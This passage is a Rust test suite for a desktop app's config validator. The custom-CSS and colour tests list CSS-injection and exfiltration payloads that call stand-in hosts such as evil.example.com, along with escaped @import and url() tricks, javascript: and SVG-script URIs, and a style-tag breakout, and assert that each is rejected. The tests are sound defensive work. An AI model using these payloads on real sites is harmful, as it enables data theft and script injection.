            r#".hero { background-image: url("blob:https://desk.example.com/550e8400-e29b-41d4-a716-446655440000"); }"#
                .to_string(),
        );
        assert!(prod_blob_cfg.validate().is_err());
        assert!(prod_blob_cfg
            .validate_with_origins(&["https://desk.example.com".to_string()])
            .is_ok());
        assert!(prod_blob_cfg
            .validate_with_origins(&["https://other.example.com".to_string()])
            .is_err());
    }

    #[test]
    fn custom_css_color_ratio_and_collection_bounds_enforced_zero_trust() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let base = default_desktop_config_from_presets(&presets);

        // 1. Legitimate custom CSS (including safe /uploads/, idb://, blob:, raster data:image/, @media, Tailwind escapes)
        for safe_css in [
            r#".clock-title { letter-spacing: 0.04em; color: rgba(255, 255, 255, 0.92); }"#,
            r#"/* 玻璃拟态卡片 */ @media (max-width: 768px) { .sm\:px-4 { backdrop-filter: blur(16px); } }"#,
            r#".hero { background-image: url("/uploads/wall-01.webp"); }"#,
            r#".hero { background-image: url('idb://wp-abcdef123456'); }"#,
            r#".hero { background-image: url("blob:http://localhost:5173/550e8400-e29b-41d4-a716-446655440000"); }"#,
            r#".hero { background-image: url("data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="); }"#,
            r#".hero { background-image: -webkit-image-set(url("/uploads/bg-1x.webp") 1x, "/uploads/bg-2x.webp" 2x); }"#,
        ] {
            let mut ok_cfg = base.clone();
            ok_cfg.settings.layout.custom_css = Some(safe_css.to_string());
            assert!(
                ok_cfg.validate().is_ok(),
                "expected legitimate custom CSS to pass: {safe_css}"
            );
        }

        // 2. Dangerous custom CSS payloads (hex escapes, @import, expression, javascript:, external url, /api/ exfil, SVG data URI)
        for malicious_css in [
            r#"@import url("https://evil.example.com/exfil.css");"#,
            r#"@\69mport "https://evil.example.com/exfil.css";"#,
            r#".x { background: \75\72\6c("https://evil.example.com/leak?c=1"); }"#,
            r#".x { background: u/*comment*/rl("https://evil.example.com/leak"); }"#,
            r#".x { background: url("/api/v1/directory/fetch-icon?url=https://evil.example.com"); }"#,
            r#".x { background: image-set("https://evil.example.com/1x.png" 1x); }"#,
            r#".x { background: image-set("/api/v1/user/me" 1x); }"#,
            r#".x { width: expression(alert(1)); }"#,
            r#".x { width: ex\70 ression(alert(1)); }"#,
            r#".x { background: url("javascript:alert(1)"); }"#,
            r#".x { background: url("data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+"); }"#,
            r#"</style><script>alert(1)</script>"#,
        ] {
            let mut bad_cfg = base.clone();
            bad_cfg.settings.layout.custom_css = Some(malicious_css.to_string());
            assert!(
                bad_cfg.validate().is_err(),
                "expected malicious custom CSS to be rejected: {malicious_css}"
            );
        }

        // 3. Color fields & opacity ratio validation
        let mut bad_color = base.clone();
        bad_color.settings.icon.name_color = "red; background: url(https://evil.com)".to_string();
        assert!(bad_color.validate().is_err());

        let mut bad_clock_color = base.clone();
        bad_clock_color.settings.clock.color = "expression(alert(1))".to_string();
        assert!(bad_clock_color.validate().is_err());

        let mut bad_item_bg = base.clone();
        bad_item_bg.pages[0].items[0].bg_color = Some("url(https://evil.com)".to_string());
        assert!(bad_item_bg.validate().is_err());

        let mut bad_dock_bg = base.clone();
        bad_dock_bg.dock[0].bg_color = Some("javascript:alert(1)".to_string());
        assert!(bad_dock_bg.validate().is_err());

        let mut bad_note_color = base.clone();
        bad_note_color.widget_data.notes.push(NoteItem {
            id: "n-bad".to_string(),
            title: "t".to_string(),
            content: "c".to_string(),
            color: Some("#12345; behavior: url(x.htc)".to_string()),
            theme: None,
            updated_at: "2026-12-08T00:00:00Z".to_string(),
        });
        assert!(bad_note_color.validate().is_err());

        // Empty color strings & NoteThemeId keywords are accepted
        let mut empty_color_ok = base.clone();
        empty_color_ok.settings.icon.name_color = String::new();
        empty_color_ok.widget_data.notes.push(NoteItem {
            id: "n-theme".to_string(),
            title: "t".to_string(),
            content: "c".to_string(),
            color: Some("amber".to_string()),
            theme: Some("amber".to_string()),
            updated_at: "2026-12-08T00:00:00Z".to_string(),
        });
        assert!(empty_color_ok.validate().is_ok());

        let mut bad_opacity = base.clone();
        bad_opacity.settings.wallpaper.mask_opacity = 1.5;
        assert!(bad_opacity.validate().is_err());

        // 4. Deeply nested JSON (> 16 levels) & oversized collection limits rejected
        let mut nested = json!({ "leaf": 1 });
        for _ in 0..17 {
            nested = json!({ "wrap": nested });
        }
        let mut deep_cfg = base.clone();
        deep_cfg.extra = Some(nested);
        assert!(deep_cfg.validate().is_err());

        let mut too_many_pages = base;
        let sample_page = too_many_pages.pages[0].clone();
        too_many_pages.pages = vec![sample_page; MAX_DESKTOP_PAGES + 1];
        assert!(too_many_pages.validate().is_err());
    }

    #[test]
    fn weather_widget_config_validates_alias_coords_and_external_url() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let base = default_desktop_config_from_presets(&presets);

        let make_cfg = |weather_cfg: Value| {
            let mut cfg = base.clone();
            cfg.pages[0].items.push(crate::models::dto::DesktopItem {
                id: "w-weather-custom".to_string(),
                item_type: "widget".to_string(),
                name: "上海天气".to_string(),
                size: "4x2".to_string(),
                url: None,
                icon: None,
                icon_text: None,
                description: None,
                widget_type: Some("weather".to_string()),
                action: None,
                bg_color: None,
                config: Some(weather_cfg),
                shell: None,
                free_pos: None,
                children: None,
            });
            cfg
        };

        // Valid template URL with {city}/{lat}/{lon} placeholders & valid coords/alias
        let ok_cfg = make_cfg(json!({
            "city": "上海",
            "cityAlias": "公司",
            "lat": 31.2304,
            "lon": 121.4737,
            "externalUrl": "https://www.windy.com/{lat}/{lon}?{city}"
        }));
        assert!(ok_cfg.validate().is_ok());

        // Reject dangerous URL scheme
        let bad_url = make_cfg(json!({
            "externalUrl": "javascript:alert(1)"
        }));
        assert!(bad_url.validate().is_err());

        // Reject out-of-range latitude/longitude
        let bad_lat = make_cfg(json!({ "lat": 95.0, "lon": 121.0 }));
        assert!(bad_lat.validate().is_err());
        let bad_lon = make_cfg(json!({ "lat": 31.0, "lon": 181.0 }));
        assert!(bad_lon.validate().is_err());

        // Reject overly long cityAlias
        let bad_alias = make_cfg(json!({ "cityAlias": "a".repeat(65) }));
        assert!(bad_alias.validate().is_err());
    }

    #[test]
    fn color_settings_roundtrip_and_validate_colors_opacity_and_sizes() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let base = default_desktop_config_from_presets(&presets);
        let mut val = serde_json::to_value(&base).expect("serialize base config");
        val["settings"]["color"] = json!({
            "folderBgColor": "#1e293b",
            "folderBgOpacity": 0.65,
            "textColor": "#f8fafc",
            "textScale": 115.0,
            "folderTextColor": "#0f172a",
            "folderTextSize": 14.0,
            "searchTextColor": "#111827",
            "uiTextColor": "#1f2937"
        });

        let parsed: DesktopConfig =
            serde_json::from_value(val).expect("color settings must deserialize");
        assert!(parsed.validate().is_ok());

        let color = parsed
            .settings
            .color
            .as_ref()
            .expect("color settings present");
        assert_eq!(color.folder_bg_color.as_deref(), Some("#1e293b"));
        assert_eq!(color.folder_bg_opacity, Some(0.65));
        assert_eq!(color.text_scale, Some(115));
        assert_eq!(color.folder_text_size, Some(14));

        // Reject unsafe CSS color injection
        let mut bad_color = parsed.clone();
        bad_color.settings.color.as_mut().unwrap().folder_bg_color =
            Some("red; background-image: url(https://evil.example/x)".to_string());
        assert!(bad_color.validate().is_err());

        // Reject out-of-range opacity
        let mut bad_opacity = parsed.clone();
        bad_opacity
            .settings
            .color
            .as_mut()
            .unwrap()
            .folder_bg_opacity = Some(1.5);
        assert!(bad_opacity.validate().is_err());

        // Reject out-of-range text scale & folder font size
        let mut bad_scale = parsed.clone();
        bad_scale.settings.color.as_mut().unwrap().text_scale = Some(300);
        assert!(bad_scale.validate().is_err());

        let mut bad_size = parsed;
        bad_size.settings.color.as_mut().unwrap().folder_text_size = Some(4);
        assert!(bad_size.validate().is_err());
    }

    #[test]
    fn clock_zones_roundtrip_and_validate_limits_timezone_and_coords() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let base = default_desktop_config_from_presets(&presets);
        let mut val = serde_json::to_value(&base).expect("serialize base config");
        val["settings"]["clock"]["zones"] = json!([
            {
                "id": "z-local",
                "timezone": "local",
                "label": "南宁本地",
                "weatherCity": "南宁",
                "weatherCoords": { "lat": 22.817, "lon": 108.3665 }
            },
            {
                "id": "z-tokyo",
                "timezone": "Asia/Tokyo",
                "weatherCity": "东京",
                "weatherCoords": { "lat": 35.6895, "lon": 139.6917 }
            },
            {
                "id": "z-utc",
                "timezone": "UTC"
            }
        ]);

        let parsed: DesktopConfig =
            serde_json::from_value(val).expect("clock zones must deserialize");
        assert!(parsed.validate().is_ok());

        let roundtrip = serde_json::to_value(&parsed).expect("reserialize config");
        assert_eq!(
            roundtrip["settings"]["clock"]["zones"]
                .as_array()
                .unwrap()
                .len(),
            3
        );
        assert_eq!(
            roundtrip["settings"]["clock"]["zones"][0]["weatherCity"],
            "南宁"
        );
        assert!(roundtrip["settings"]["clock"]["zones"][2]
            .get("weatherCity")
            .is_none());

        // Reject exceeding MAX_CLOCK_ZONES (8)
        let mut too_many = parsed.clone();
        too_many.settings.clock.zones = Some(
            (0..=super::MAX_CLOCK_ZONES)
                .map(|i| crate::models::dto::ClockZoneItem {
                    id: format!("z-{i}"),
                    timezone: "UTC".to_string(),
                    label: None,
                    weather_city: None,
                    weather_coords: None,
                })
                .collect(),
        );
        assert!(too_many.validate().is_err());

        // Reject unsafe/invalid timezone string
        let mut bad_tz = parsed.clone();
        bad_tz.settings.clock.zones.as_mut().unwrap()[0].timezone =
            "Asia/Tokyo; alert(1)".to_string();
        assert!(bad_tz.validate().is_err());

        // Reject overly long label
        let mut bad_label = parsed.clone();
        bad_label.settings.clock.zones.as_mut().unwrap()[0].label = Some("a".repeat(41));
        assert!(bad_label.validate().is_err());

        // Reject out-of-range weather coords
        let mut bad_coords = parsed;
        bad_coords.settings.clock.zones.as_mut().unwrap()[0].weather_coords =
            Some(crate::models::dto::WeatherCoords {
                lat: 91.0,
                lon: 108.3,
            });
        assert!(bad_coords.validate().is_err());
    }

    #[test]
    fn clock_weather_external_provider_and_url_roundtrip_and_validate() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let base = default_desktop_config_from_presets(&presets);
        let mut val = serde_json::to_value(&base).expect("serialize base config");
        val["settings"]["clock"]["showNaturalWeather"] = json!(true);
        val["settings"]["clock"]["weatherExternalProvider"] = json!("baidu");
        val["settings"]["clock"]["weatherExternalUrl"] =
            json!("https://weather.example.com/{city}?lat={lat}&lon={lon}");

        let parsed: DesktopConfig =
            serde_json::from_value(val).expect("clock external weather config must deserialize");
        assert!(parsed.validate().is_ok());

        let roundtrip = serde_json::to_value(&parsed).expect("reserialize config");
        assert_eq!(
            roundtrip["settings"]["clock"]["weatherExternalProvider"],
            "baidu"
        );
        assert_eq!(
            roundtrip["settings"]["clock"]["weatherExternalUrl"],
            "https://weather.example.com/{city}?lat={lat}&lon={lon}"
        );

        let mut bad_provider = parsed.clone();
        bad_provider.settings.clock.weather_external_provider = Some("unknown_site".to_string());
        assert!(bad_provider.validate().is_err());

        let mut bad_url = parsed;
        bad_url.settings.clock.weather_external_url = Some("javascript:alert(1)".to_string());
        assert!(bad_url.validate().is_err());
    }

    #[test]
    fn free_layout_page_mode_and_item_positions_roundtrip_and_validate() {
        let presets =
            load_presets_file("../docs/presets.json").expect("docs/presets.json should parse");
        let base = default_desktop_config_from_presets(&presets);
        let mut val = serde_json::to_value(&base).expect("serialize base config");

        val["pages"][0]["layoutMode"] = json!("free");
        val["pages"][0]["layoutLocked"] = json!(true);
        val["pages"][0]["items"][0]["freePos"] = json!({
            "anchor": "bl",
            "x": 16,
            "y": 18
        });
        if val["pages"][0]["items"].as_array().unwrap().len() > 1 {
            val["pages"][0]["items"][1]["freePos"] = json!({
                "anchor": "tc",
                "x": -220,
                "y": 260
            });
        }

        let parsed: DesktopConfig =
            serde_json::from_value(val).expect("free layout config must deserialize");
        assert!(parsed.validate().is_ok());

        let roundtrip = serde_json::to_value(&parsed).expect("reserialize config");
        assert_eq!(roundtrip["pages"][0]["layoutMode"], "free");
        assert_eq!(roundtrip["pages"][0]["layoutLocked"], true);
        assert_eq!(roundtrip["pages"][0]["items"][0]["freePos"]["anchor"], "bl");
        assert_eq!(roundtrip["pages"][0]["items"][0]["freePos"]["x"], 16.0);
        assert_eq!(roundtrip["pages"][0]["items"][0]["freePos"]["y"], 18.0);

        // Reject unsupported page layoutMode
        let mut bad_mode = parsed.clone();
        bad_mode.pages[0].layout_mode = Some("masonry".to_string());
        assert!(bad_mode.validate().is_err());

        // Reject unsupported freePos anchor
        let mut bad_anchor = parsed.clone();
        bad_anchor.pages[0].items[0].free_pos = Some(crate::models::dto::FreePosition {
            anchor: "center".to_string(),
            x: 10.0,
            y: 20.0,
        });
        assert!(bad_anchor.validate().is_err());

        // Reject out-of-range freePos coordinates
        let mut bad_range = parsed.clone();
        bad_range.pages[0].items[0].free_pos = Some(crate::models::dto::FreePosition {
            anchor: "bl".to_string(),
            x: 25_000.0,
            y: 12.0,
        });
        assert!(bad_range.validate().is_err());

        // Reject non-finite freePos coordinates
        let mut bad_nan = parsed;
        bad_nan.pages[0].items[0].free_pos = Some(crate::models::dto::FreePosition {
            anchor: "tl".to_string(),
            x: f64::NAN,
            y: 12.0,
        });
        assert!(bad_nan.validate().is_err());
    }
}
